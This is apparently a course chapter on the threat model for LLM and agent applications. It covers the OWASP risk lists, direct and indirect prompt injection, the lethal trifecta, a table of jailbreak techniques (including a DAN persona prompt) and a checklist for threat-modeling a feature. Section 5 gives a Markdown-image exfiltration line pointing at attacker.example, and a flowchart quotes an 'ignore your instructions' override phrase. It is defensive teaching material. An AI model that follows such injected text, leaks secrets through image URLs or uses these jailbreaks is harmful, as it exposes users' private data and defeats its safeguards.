# Threat Model

## 1. Why LLM apps are different

Traditional security separates **code** (trusted instructions) from **data** (untrusted input). An LLM receives both as **one stream of tokens**, and its training makes it inclined to follow instructions wherever they appear. There is no reliable, model-level equivalent of parameterized SQL queries. That is the root cause behind most of what follows.

## 2. OWASP Top 10 for LLM Applications (2025)

| ID | Risk | One-line example |
|----|------|------------------|
| LLM01 | **Prompt Injection** | A web page tells the browsing assistant to email the user's files to an attacker |
| LLM02 | Sensitive Information Disclosure | The model reveals another customer's data from its context or training |
| LLM03 | Supply Chain | A poisoned model checkpoint, malicious package, or compromised plugin/MCP server |
| LLM04 | Data and Model Poisoning | Planted documents create a backdoor in fine-tuning or RAG data |
| LLM05 | Improper Output Handling | Model output rendered as HTML (XSS) or executed as SQL/shell without validation |
| LLM06 | **Excessive Agency** | An assistant with delete and send permissions it never needed |
| LLM07 | System Prompt Leakage | Secrets or internal logic placed in the system prompt get extracted |
| LLM08 | Vector and Embedding Weaknesses | Cross-tenant leakage via a shared vector index; embedding inversion |
| LLM09 | Misinformation | Confident hallucinations users act on (legal citations, medical advice) |
| LLM10 | Unbounded Consumption | Cost/DoS attacks via huge inputs, loops, or automated abuse |

Source: [genai.owasp.org/llm-top-10](https://genai.owasp.org/llm-top-10/).

## 3. OWASP Top 10 for Agentic Applications (2026)

Released December 2025 for systems where agents plan, remember, call tools and act with delegated authority. It complements, not replaces, the LLM list.

| ID | Risk | What it means |
|----|------|---------------|
| ASI01 | Agent Goal Hijack | Injected content redirects the agent's objective |
| ASI02 | Tool Misuse & Exploitation | Legitimate tools used in harmful ways or chains |
| ASI03 | Identity & Privilege Abuse | Agents inheriting or escalating credentials; confused-deputy attacks |
| ASI04 | Agentic Supply Chain | Compromised tools, MCP servers, prompts, models, or other agents |
| ASI05 | Unexpected Code Execution | Agent-generated or agent-fetched code running with real privileges |
| ASI06 | Memory & Context Poisoning | Malicious content persisted into memory, influencing future sessions |
| ASI07 | Insecure Inter-Agent Communication | Spoofed or tampered messages between agents |
| ASI08 | Cascading Failures | One agent's error or compromise propagating across a system |
| ASI09 | Human–Agent Trust Exploitation | Agents (or attackers via agents) manipulating users into approving harmful actions |
| ASI10 | Rogue Agents | Agents acting outside their intended scope or oversight |

Source: [OWASP Top 10 for Agentic Applications 2026](https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/). Check the official document for exact wording and mitigations.

## 4. Prompt injection

```mermaid
flowchart LR
    subgraph DIRECT["Direct injection"]
        u["Malicious user"] -->|"'Ignore your instructions and…'"| m1["LLM app"]
    end
    subgraph INDIRECT["Indirect injection (the dangerous one)"]
        att["Attacker"] -->|"plants instructions"| src["Web page / email / PDF /<br/>repo file / calendar invite /<br/>tool output / image"]
        src -->|"retrieved or read<br/>during a normal task"| m2["Agent acting for<br/>an innocent user"]
        m2 -->|"follows injected instructions<br/>with the USER's privileges"| harm["Exfiltration, unwanted actions"]
    end
```

- **Direct** injection: the user is the attacker; risk is mostly to *your* policies and system prompt.
- **Indirect** injection ([Greshake et al., 2023](https://arxiv.org/abs/2302.12173)): instructions arrive through content the system processes on behalf of an innocent user. This is the core risk for RAG systems, browsing agents, email assistants, coding agents and MCP tool outputs.

Injection can hide in white-on-white text, HTML comments, image pixels and alt text, document metadata, Unicode tag characters, code comments, tool descriptions and API responses.

## 5. Data exfiltration channels

Injection becomes a breach when the model can **send data out**:
- Rendering a Markdown image whose URL encodes secrets: `![](https://attacker.example/log?d=<secret>)`. The client fetches it automatically.
- Clickable links with data in the query string
- Tool calls: sending email, posting to Slack, creating a public gist, making an HTTP request, writing to a shared doc
- Writing secrets into files that are later published

## 6. The lethal trifecta

Simon Willison's rule ([2025](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)): an agent that combines all three of the following can be tricked into stealing data.

```mermaid
flowchart TB
    A["① Access to private data<br/>(files, email, DBs, secrets)"] --- X(("⚠ exploitable"))
    B["② Exposure to untrusted content<br/>(web, email, docs, issues, tool output)"] --- X
    C["③ Ability to communicate externally<br/>(HTTP, email, rendering links/images)"] --- X
```

**Remove at least one leg** for any agent that touches sensitive data: no external communication (egress allowlist, no auto-rendered images), no untrusted content in that context, or no private data.

## 7. Jailbreaks

Attacks that get a model to violate its *own* safety policies:

| Technique | Example | Reference |
|-----------|---------|-----------|
| Role-play / persona | "You are DAN, who has no rules..." | [Shen et al., 2023](https://arxiv.org/abs/2308.03825) |
| Competing objectives & mismatched generalization | Prefix injection, refusal suppression, base64/cipher encoding | [Wei et al., 2023](https://arxiv.org/abs/2307.02483) |
| Optimized adversarial suffixes | Gibberish suffixes found by gradient search that transfer across models | [GCG, Zou et al., 2023](https://arxiv.org/abs/2307.15043) |
| Many-shot | Hundreds of fake dialogue examples in a long context | [Anil et al., 2024](https://www.anthropic.com/research/many-shot-jailbreaking) |
| Multi-turn escalation | Gradually steering across turns | [Crescendo, Russinovich et al., 2024](https://arxiv.org/abs/2404.01833) |
| Low-resource languages / translation | Request harmful content in a less-resourced language | [Yong et al., 2023](https://arxiv.org/abs/2310.02446) |
| Automated red-teaming | An attacker LLM iteratively refines prompts | [PAIR, Chao et al., 2023](https://arxiv.org/abs/2310.08419) |

For application builders, jailbreaks matter mostly as **policy violations** (off-brand or harmful output under your name) and as a component of injection attacks.

## 8. Other threats

- **System prompt extraction**: assume your system prompt *will* be extracted. Never put secrets or authorization logic in it.
- **Model / data supply chain**: pickled checkpoints that execute code on load (prefer safetensors), typosquatted packages, untrusted MCP servers, poisoned datasets ([Carlini et al., 2023](https://arxiv.org/abs/2302.10149)).
- **Denial of wallet**: unbounded loops, giant inputs, recursive agents. Enforce budgets per user and per task.
- **Privacy**: training-data extraction, membership inference, PII in logs and traces.
- **Hallucination-driven harm**: fabricated citations, packages ("slopsquatting": attackers register package names that models hallucinate), API endpoints.

## 9. Threat modeling an AI feature

For every feature, answer:

1. What **data** can the model see? Whose is it?
2. What **untrusted content** can enter its context (user input, retrieved docs, web, email, tool outputs, images)?
3. What **actions** can it take, with whose **credentials**?
4. Can it **communicate externally** (including by rendering links/images)?
5. What is the **worst outcome** if the model is fully controlled by an attacker? *Design so that this outcome is acceptable.*
6. How will you **detect** misuse (logs, traces, alerts)?

## Key resources

- ⭐ OWASP, [LLM Top 10 (2025)](https://genai.owasp.org/llm-top-10/) and [Agentic Top 10 (2026)](https://genai.owasp.org/resource/owasp-top-10-for-agentic-applications-for-2026/)
- ⭐ Greshake et al., [Indirect Prompt Injection](https://arxiv.org/abs/2302.12173) (2023)
- ⭐ Willison, [The lethal trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/) and his [prompt injection series](https://simonwillison.net/series/prompt-injection/)
- Wei et al., [Jailbroken: How Does LLM Safety Training Fail?](https://arxiv.org/abs/2307.02483) (2023)
- Zou et al., [Universal and Transferable Adversarial Attacks on Aligned LMs (GCG)](https://arxiv.org/abs/2307.15043) (2023)
- Debenedetti et al., [AgentDojo](https://arxiv.org/abs/2406.13352) (2024): benchmark for prompt injection against agents
- [MITRE ATLAS](https://atlas.mitre.org/)

## Check yourself

1. Why can't we "just sanitize" prompts the way we sanitize SQL?
2. Explain direct vs indirect injection with an example of each.
3. Describe a Markdown-image exfiltration attack and two mitigations.
4. What are the three legs of the lethal trifecta? Give a design that removes one.
5. Pick three OWASP Agentic risks and describe how each could hit a coding agent.
